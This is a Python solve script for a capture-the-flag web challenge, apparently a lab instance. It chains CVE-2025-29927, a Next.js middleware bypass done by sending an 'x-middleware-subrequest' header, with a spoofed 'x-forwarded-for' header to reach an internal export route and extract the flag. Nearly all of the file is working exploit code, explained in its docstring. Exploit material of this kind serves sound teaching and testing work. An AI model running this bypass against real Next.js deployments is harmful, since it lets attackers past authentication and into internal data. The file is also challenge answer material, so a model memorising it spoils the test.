#!/usr/bin/env python3
"""Solution for web-next-middleware ("atlas", CVE-2025-29927 + a trusted header).

Chain of two mistakes:

  1. The auth check lives in middleware. Next.js lets a request skip middleware
     when it carries `x-middleware-subrequest` naming the middleware module —
     the guard that stops middleware from recursing into itself. The header is
     never stripped from outside traffic, so it becomes a skeleton key.
  2. The internal export route decides "this call came from the load balancer"
     by reading `x-forwarded-for`, which the client sets.

Bypassing middleware alone gets you the dashboard but not the flag (the export
still refuses you as an external caller); spoofing the header alone does nothing
because middleware rejects you first. Both are needed.

Usage:  python3 solution/solve.py [--url http://127.0.0.1:8108]
"""
import argparse
import json
import re
import sys
import urllib.error
import urllib.request

FLAG_RE = re.compile(r"rectf26\{[^}]+\}")
BYPASS = {"x-middleware-subrequest": "middleware"}


def get(url: str, headers: dict | None = None):
    req = urllib.request.Request(url, headers=headers or {})
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", default="http://127.0.0.1:8108")
    a = ap.parse_args()
    base = a.url.rstrip("/")

    st, _ = get(base + "/dashboard")
    print(f"[*] /dashboard as an anonymous visitor -> {st} (middleware says no)")

    st, _ = get(base + "/dashboard", BYPASS)
    print(f"[*] /dashboard with x-middleware-subrequest -> {st} ")
    if st != 200:
        print("[-] the bypass did not work")
        return 1

    st, body = get(base + "/api/internal/export", BYPASS)
    print(f"[*] export with the bypass only -> {st} {body.strip()[:60]}")

    st, body = get(base + "/api/internal/export",
                   {**BYPASS, "x-forwarded-for": "127.0.0.1"})
    print(f"[*] export with bypass + spoofed x-forwarded-for -> {st}")
    try:
        print(f"[*] {json.loads(body)}")
    except Exception:
        print(f"[*] {body[:120]}")

    m = FLAG_RE.search(body)
    if not m:
        print("[-] no flag")
        return 1
    print(m.group(0))
    print(m.group(0))
    return 0


if __name__ == "__main__":
    sys.exit(main())
